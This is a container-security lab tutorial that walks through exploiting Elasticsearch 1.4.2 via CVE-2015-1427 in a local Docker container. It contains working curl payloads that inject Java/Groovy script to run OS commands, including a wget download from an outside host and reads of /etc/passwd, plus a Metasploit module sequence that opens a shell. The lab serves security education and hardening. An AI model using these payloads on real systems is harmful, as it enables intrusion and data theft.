# Introduction

Running applications vulnerable to security exploits can expose your system to hackers. This could result in downtime, data loss or important information disclosure that can have in-reversal impact on a company.

In this scenario you'll see how easy it is for hackers to break into applications using curl commands. The scenario uses an older version of Elasticsearch which was vulnerable to a remote exploit and detailed in CVE-2015-1427.

Given how easy it is for attackers to identify and exploit applications it's increasingly important to ensure that you have the correct container security in place.

# Lab Exercise

## Step 1 - Start Container

To start we'll launch a container running Elasticsearch 1.4.2 which we'll later exploit.

### Task

Launch the container

### **`docker run -d -p 9200:9200 --name es benhall/elasticsearch:1.4.2`**

### Container Security

By default Docker drops certain Linux capabilities and blocks syscalls to add a default level of security. As a result, the attacker is isolated and the host protect from different attack angles a hacker might use.

## Step 2 - Exploit Container

This particular exploit took advantage of the Elasticsearch search capabilities. In order for the attack to work, it requires data.

**Insert Data**

Use cURL to add a record. ElasticSearch can take a minute to launch, so you may find it's not listening yet.

### **`curl -XPUT 'http://docker:9200/twitter/user/kimchy1' -d '{ "name" : "Shay Banon" }'`**

## Exploit via CVE-2015-1427

With data inserted, we can now exploit the database. An empty instance is not vulnerable to the problem.

This particular version of Elasticsearch (1.4.2) allowed Java code to be used as part of the search. While whitelisting existed, there are other ways to gain access to the Java API required to potentially case damage.

In this case we're using Java to get access to the Operating System name.

### **`curl http://docker:9200/_search?pretty -XPOST -d '{"script_fields": {"myscript": {"script": "java.lang.Math.class.forName(\"java.lang.System\").getProperty(\"os.name\")"}}}'`**

This command makes external HTTP requests to download additional files. HTTPBin echos the results on the HTTP request, but this could be additional applications to launch additional attacks.

### **`curl http://docker:9200/_search?pretty -XPOST -d '{"script_fields": {"myscript": {"script": "java.lang.Math.class.forName(\"java.lang.Runtime\").getRuntime().exec(\"wget -O /tmp/testy http://httpbin.org/get\")"}}}'`**

Once the process has been started, we can read the file off disk.

### **`curl http://docker:9200/_search?pretty -XPOST -d '{"script_fields": {"myscript": {"script": "java.lang.Math.class.forName(\"java.lang.Runtime\").getRuntime().exec(\"cat /tmp/testy\").getText()"}}}'`**

We can also read potentially sensitive files such as a passwd.

### **`curl http://docker:9200/_search?pretty -XPOST -d '{"script_fields": {"myscript": {"script": "java.lang.Math.class.forName(\"java.lang.Runtime\").getRuntime().exec(\"cat /etc/passwd\").getText()"}}}'`**

Because we're running inside a container this won't expose information from our host. This default Docker security gives us huge advantages over running directly on the host.

## Step 3 - Metasploit

The Metasploit Project is a computer security project that provides information about security vulnerabilities and aids in penetration testing and IDS signature development.

Metasploit is a collection of exploits that can be used to test vulnerabilities.

### Start Metasploit

### **`docker run -it --link es:es --entrypoint bash benhall/metasploit`**

Fix launch script and start (it can take a few moments to initialise, create the database schema and load the framework).

### **`chmod +x start.sh && ./start.sh`**

## Exploit ES via Metasploit

### **`use exploit/multi/elasticsearch/search_groovy_script`**

### **`set TARGET 0`**

### **`set RHOST es`**

### **`exploit`**

## You have shell access to ES container!

### **`ls`**

### **`ls /`**

In this scenario we demonstrated how easy it could be for attackers to break into applications running inside a container. By default Docker's security protects the host and system and exposing information such as .ssh keys or passwords.

However, it demonstrates that people still need to be aware of which version of software they're running and potential vulnerabilities which is may contain. Docker's security gives you a greater level of protection than running the process on the host, however there still needs to be a strong security practice in place.

In future scenarios we cover additional Docker security features to reduce the attack surface area.